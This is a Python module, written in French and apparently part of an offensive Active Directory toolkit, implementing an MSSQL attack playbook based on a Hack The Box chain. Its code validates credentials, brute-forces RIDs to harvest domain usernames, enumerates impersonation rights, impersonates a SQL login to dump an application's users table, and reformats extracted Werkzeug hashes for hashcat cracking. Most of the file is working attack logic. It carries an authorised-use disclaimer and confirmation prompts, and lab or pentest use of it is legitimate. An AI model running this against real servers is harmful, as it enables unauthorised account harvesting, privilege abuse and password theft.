#!/usr/bin/env python3
"""
mssql - Énumération et abus MSSQL (point d'entrée fréquent en AD).

Issu de la chaîne HTB Eighteen : login MSSQL local -> impersonation d'un
principal (appdev) -> accès à une base applicative -> récupération d'un hash.

Modèle d'exécution : découverte exécutée (non destructive), actions d'abus
(impersonation, requêtes sur base applicative) proposées avec confirmation.

Couvre :
  - validation des creds (netexec mssql, --local-auth géré)
  - RID brute via MSSQL (harvest d'users du domaine sans SMB/LDAP)
  - énumération via mssqlclient : DBs, logins, liens, droits d'impersonation
  - suivi d'une chaîne d'impersonation (exec_as_login) et lecture de tables
  - détection de hashs (Werkzeug) dans les données, avec reformatage hashcat

USAGE LÉGITIME UNIQUEMENT : cible autorisée (mission, lab, CTF).

Exemples :
  adkit.py playbook mssql 10.10.10.5 -u kevin -p 'pass' --local-auth
  adkit.py playbook mssql 10.10.10.5 -u kevin -p 'pass' --local-auth \
           --impersonate appdev --database financial_planner
"""

import argparse
from datetime import datetime
from pathlib import Path

from ..core import Runner
from ..crack import is_werkzeug_hash, werkzeug_to_hashcat, hashcat_hint


# ---------------------------------------------------------------------------
# Construction des arguments d'auth
# ---------------------------------------------------------------------------

def _nxc_mssql_auth(creds: dict, local_auth: bool) -> list[str]:
    args = []
    if creds.get("username"):
        args += ["-u", creds["username"]]
    if creds.get("password"):
        args += ["-p", creds["password"]]
    elif creds.get("hash"):
        args += ["-H", creds["hash"]]
    if local_auth:
        args += ["--local-auth"]
    return args


def _mssqlclient_target(creds: dict, domain: str, target: str,
                        local_auth: bool) -> str:
    """
    Construit la chaîne de connexion impacket mssqlclient :
      DOMAIN/user:pass@target  (ou  ./user:pass@target en local-auth)
    """
    user = creds.get("username", "")
    pw = creds.get("password", "")
    realm = "." if local_auth else (domain or target)
    return f"{realm}/{user}:{pw}@{target}"


# ---------------------------------------------------------------------------
# Découverte (exécutée)
# ---------------------------------------------------------------------------

def validate_creds(runner, target, creds, local_auth):
    """Valide les creds MSSQL (repère le besoin de --local-auth)."""
    cmd = ["netexec", "mssql", target] + _nxc_mssql_auth(creds, local_auth)
    return runner.run(cmd, name="mssql_validate", timeout=200)


def rid_brute(runner, target, creds, local_auth):
    """
    RID brute via MSSQL : harvest des users du domaine même sans SMB/LDAP
    exposés. Parse les lignes du domaine pour extraire les <first>.<last>.
    """
    cmd = ["netexec", "mssql", target] + _nxc_mssql_auth(creds, local_auth)
    cmd += ["--rid-brute"]
    res = runner.run(cmd, name="mssql_rid_brute", timeout=300)

    text = res.get("stdout", "")
    users = set()
    import re
    # Lignes type "...: DOMAIN\\first.last" (on cible le format prénom.nom)
    for m in re.finditer(r"[A-Z0-9]+\\([a-z]+\.[a-z]+)", text):
        users.add(m.group(1))
    if users:
        uf = runner.outdir / "users.txt"
        uf.write_text("\n".join(sorted(users)) + "\n")
        runner._log(f"MSSQL : {len(users)} users harvestés -> {uf.name}")
        res["users_file"] = str(uf)
    else:
        runner._log("MSSQL : aucun user <prénom.nom> via RID brute.")
    return res


def _mssql_query(runner, conn, query, name, confirm=False, action_desc=None):
    """
    Exécute une requête via mssqlclient en mode batch (-q). Selon `confirm`,
    passe par run() (découverte) ou run_confirmed() (abus).
    """
    cmd = ["mssqlclient.py", conn, "-q", query]
    if confirm:
        return runner.run_confirmed(
            cmd, name=name, action_desc=action_desc or query,
            danger="med", timeout=200)
    return runner.run(cmd, name=name, timeout=200)


def enum_database(runner, conn):
    """
    Énumération non destructive via mssqlclient : DBs, logins, liens,
    droits d'impersonation. Une requête par aspect pour des .out lisibles.
    """
    results = []
    queries = {
        "mssql_enum_dbs":
            "SELECT name, is_trustworthy_on FROM sys.databases;",
        "mssql_enum_logins":
            "SELECT name, type_desc, is_disabled FROM sys.server_principals "
            "WHERE type IN ('S','U','G');",
        "mssql_enum_links":
            "EXEC sp_linkedservers;",
        "mssql_enum_impersonate":
            "SELECT pr.name AS grantee, pr2.name AS grantor "
            "FROM sys.server_permissions pe "
            "JOIN sys.server_principals pr ON pe.grantee_principal_id = "
            "pr.principal_id "
            "JOIN sys.server_principals pr2 ON pe.grantor_principal_id = "
            "pr2.principal_id WHERE pe.permission_name = 'IMPERSONATE';",
    }
    for name, q in queries.items():
        results.append(_mssql_query(runner, conn, q, name))
    return results


# ---------------------------------------------------------------------------
# Abus : impersonation + lecture de base applicative (confirmés)
# ---------------------------------------------------------------------------

def impersonate_and_loot(runner, conn, impersonate, database):
    """
    Suit une chaîne d'impersonation et lit les tables de la base applicative.
    Chaque action passe par run_confirmed (impact : usurpation de principal).
    Scanne les résultats pour des hashs Werkzeug et propose le reformatage.
    """
    results = []

    # 1) Lister les tables de la base ciblée, en s'impersonnant.
    list_tables_q = (
        f"EXECUTE AS LOGIN = '{impersonate}'; "
        f"USE {database}; "
        f"SELECT name FROM sys.objects WHERE type='U';"
    )
    r1 = _mssql_query(
        runner, conn, list_tables_q, name="mssql_imp_tables",
        confirm=True,
        action_desc=f"S'impersonner '{impersonate}' et lister les tables de "
                    f"'{database}'")
    results.append(r1)

    # 2) Dump de la table 'users' si elle existe (cible classique de creds).
    dump_users_q = (
        f"EXECUTE AS LOGIN = '{impersonate}'; "
        f"USE {database}; "
        f"SELECT * FROM users;"
    )
    r2 = _mssql_query(
        runner, conn, dump_users_q, name="mssql_imp_users",
        confirm=True,
        action_desc=f"S'impersonner '{impersonate}' et dumper la table "
                    f"'users' de '{database}'")
    results.append(r2)

    # 3) Détection de hashs Werkzeug dans la sortie + reformatage hashcat.
    if r2.get("status") == "ok":
        _extract_werkzeug(runner, r2.get("stdout", ""))
    return results


def _extract_werkzeug(runner, text):
    """Repère les hashs Werkzeug dans un texte, les reformate pour hashcat."""
    found = []
    for token in text.split():
        if is_werkzeug_hash(token):
            converted = werkzeug_to_hashcat(token)
            if converted:
                found.append(converted)
    if not found:
        return
    out = runner.outdir / "werkzeug_hashes_hashcat.txt"
    out.write_text("\n".join(found) + "\n")
    runner._log(f"MSSQL : {len(found)} hash(s) Werkzeug reformaté(s) -> "
                f"{out.name}")
    print(f"\n[+] {len(found)} hash Werkzeug prêt(s) pour hashcat (mode 10900) :")
    for h in found:
        print(f"    {h}")
    print(f"    {hashcat_hint(found[0])}")


# ---------------------------------------------------------------------------
# Orchestration
# ---------------------------------------------------------------------------

def main(argv=None):
    p = argparse.ArgumentParser(description="Playbook MSSQL (énum + abus).")
    p.add_argument("target", help="IP ou hostname de l'instance MSSQL")
    p.add_argument("-d", "--domain", default="")
    p.add_argument("-u", "--username", default="")
    p.add_argument("-p", "--password", default="")
    p.add_argument("-H", "--hash", default="")
    p.add_argument("--local-auth", action="store_true",
                   help="Auth locale MSSQL (compte SQL, pas domaine)")
    p.add_argument("--impersonate", default="",
                   help="Login à impersonner (ex: appdev)")
    p.add_argument("--database", default="",
                   help="Base applicative à lire (ex: financial_planner)")
    p.add_argument("-o", "--outdir", default="")
    p.add_argument("--yes", action="store_true",
                   help="Auto-approuve les actions d'abus (DANGER).")
    p.add_argument("--skip", nargs="*", default=[])
    args = p.parse_args(argv)

    creds = {"username": args.username, "password": args.password,
             "hash": args.hash}
    if not args.username:
        print("[-] MSSQL nécessite au minimum -u.")
        return

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    outdir = (Path(args.outdir) if args.outdir
              else Path(f"mssql_{args.target}_{ts}")).resolve()
    runner = Runner(outdir, assume_yes=args.yes)
    runner._log(f"=== Playbook MSSQL sur {args.target} ===")

    summary = []
    sel = lambda n: n not in args.skip

    # 1) Découverte
    if sel("validate"):
        summary.append(validate_creds(runner, args.target, creds,
                                      args.local_auth))
    if sel("rid_brute"):
        summary.append(rid_brute(runner, args.target, creds, args.local_auth))

    conn = _mssqlclient_target(creds, args.domain, args.target,
                               args.local_auth)
    if sel("enum"):
        summary += enum_database(runner, conn)

    # 2) Abus (confirmés) : seulement si on a précisé impersonate + database.
    if args.impersonate and args.database and sel("loot"):
        summary += impersonate_and_loot(runner, conn, args.impersonate,
                                        args.database)
    elif args.impersonate or args.database:
        runner._log("MSSQL : --impersonate ET --database requis pour le loot "
                    "de base applicative.")

    runner.report()
    runner._log("=== Playbook MSSQL terminé ===")
    print(f"\n[+] Résultats dans : {outdir}")
